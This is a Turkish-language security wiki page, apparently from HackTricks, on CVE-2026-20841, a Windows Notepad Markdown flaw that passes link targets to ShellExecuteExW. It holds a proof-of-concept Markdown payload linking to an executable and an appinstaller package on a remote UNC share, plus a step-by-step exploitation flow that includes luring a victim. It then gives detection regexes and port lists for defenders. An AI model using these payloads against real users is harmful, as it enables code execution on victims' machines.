# <span class="translation-source-anchor" id="windows-protocol-handler--shellexecute-abuse-markdown-renderers"></span>Windows protokol işleyicisi / ShellExecute kötüye kullanımı (Markdown oluşturucuları)

{{#include ../banners/hacktricks-training.md}}

Markdown veya HTML oluşturan Windows uygulamaları, tıklanan hedefleri `ShellExecuteExW`'ye yönlendirebilir. ShellExecute kayıtlı URI şemalarını ve dosya ilişkilendirmelerini işlediğinden, bir oluşturucu her bağlantının HTTP(S) olduğunu varsaymak yerine açık bir izin listesi kullanmalıdır. Aşağıda açıklanan Not Defteri davranışı CVE-2026-20841 ile ilgilidir ve tüm oluşturucular için geçerli sayılmamalıdır.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="shellexecuteexw-surface-in-windows-notepad-markdown-mode"></span>Windows Not Defteri Markdown modunda ShellExecuteExW saldırı yüzeyi
- Not Defteri, `sub_1400ED5D0()` içinde sabit bir dize karşılaştırması kullanarak Markdown modunu **yalnızca `.md` uzantıları için** seçer.<sup>[[1]](#references)</sup>
- Desteklenen Markdown bağlantıları:
  - Standart: `[text](target)`
  - Otomatik bağlantı: `<target>` (`[target](target)` olarak oluşturulur); dolayısıyla yükler ve tespitler açısından her iki sözdizimi de önemlidir.
- Bağlantı tıklamaları, zayıf filtreleme uygulayıp ardından `ShellExecuteExW`'yi çağıran `sub_140170F60()` içinde işlenir.
- `ShellExecuteExW`, yalnızca HTTP(S)'ye değil, **yapılandırılmış herhangi bir protokol işleyicisine** yönlendirir.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="payload-considerations"></span>Yükle ilgili hususlar
- Bağlantıdaki tüm `\\` dizileri, `ShellExecuteExW` çağrılmadan önce **`\` biçimine dönüştürülür** ; bu da UNC/yol oluşturmayı ve tespitleri etkiler.
- `.md` dosyaları **varsayılan olarak Not Defteri'yle ilişkilendirilmez**; kurbanın dosyayı yine de Not Defteri'nde açıp bağlantıya tıklaması gerekir, ancak bağlantı oluşturulduktan sonra tıklanabilir olur.
- Tehlikeli şema örnekleri:<sup>[[1]](#references)</sup>
  - Yerel/UNC yükü başlatmak için `file://`.
  - App Installer akışlarını başlatmak için `ms-appinstaller://`. Yerel olarak kaydedilmiş diğer şemalar da kötüye kullanılabilir.

### <span class="translation-source-anchor" id="minimal-poc-markdown"></span>Asgari PoC Markdown'ı
```markdown
[run](file://\\192.0.2.10\\share\\evil.exe)
<ms-appinstaller://\\192.0.2.10\\share\\pkg.appinstaller>
```

### <span class="translation-source-anchor" id="exploitation-flow"></span>İstismar akışı
1. Not Defteri'nin Markdown olarak oluşturması için bir **`.md` dosyası** hazırlayın.
2. Tehlikeli bir URI şeması (`file:`, `ms-appinstaller:` veya yüklü herhangi bir işleyici) kullanan bir bağlantı ekleyin.
3. Dosyayı (HTTP/HTTPS/FTP/IMAP/NFS/POP3/SMTP/SMB veya benzeri yollarla) iletin ve kullanıcıyı dosyayı Not Defteri'nde açmaya ikna edin.
4. Tıklandığında **normalleştirilmiş bağlantı** `ShellExecuteExW`'ye iletilir ve ilgili protokol işleyicisi başvurulan içeriği kullanıcının bağlamında çalıştırır.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="detection-ideas"></span>Tespit fikirleri
- `.md` dosyalarının belge aktarımında yaygın olarak kullanılan bağlantı noktaları/protokoller üzerinden aktarımını izleyin: `20/21 (FTP)`, `80 (HTTP)`, `443 (HTTPS)`, `110 (POP3)`, `143 (IMAP)`, `25/587 (SMTP)`, `139/445 (SMB/CIFS)`, `2049 (NFS)`, `111 (portmap)`.
- Markdown bağlantılarını (standart ve otomatik bağlantı) ayrıştırın ve **büyük/küçük harf duyarsız** `file:` veya `ms-appinstaller:` ifadelerini arayın.
- Uzak kaynak erişimini yakalamaya yönelik, üretici tarafından sağlanan regex'ler:
```
(\x3C|\[[^\x5d]+\]\()file:(\x2f|\x5c\x5c){4}
(\x3C|\[[^\x5d]+\]\()ms-appinstaller:(\x2f|\x5c\x5c){2}
```
- ZDI tarafından açıklanan üretici düzeltmesi, kabul edilen hedefleri yerel dosyalar ve HTTP(S) ile sınırlar. Kayıtlı saldırı yüzeyi sisteme göre değiştiğinden, gerektiğinde algılamaları yüklü diğer protokol işleyicilerini de kapsayacak şekilde genişletin.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar
- [1] [CVE-2026-20841: Windows Not Defteri'nde keyfî kod yürütme](https://www.thezdi.com/blog/2026/2/19/cve-2026-20841-arbitrary-code-execution-in-the-windows-notepad)
- [2] [CVE-2026-20841 PoC'si](https://github.com/BTtea/CVE-2026-20841-PoC)
- [3] [Microsoft Learn — `ShellExecuteExW`](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/nf-shellapi-shellexecuteexw)

{{#include ../banners/hacktricks-training.md}}
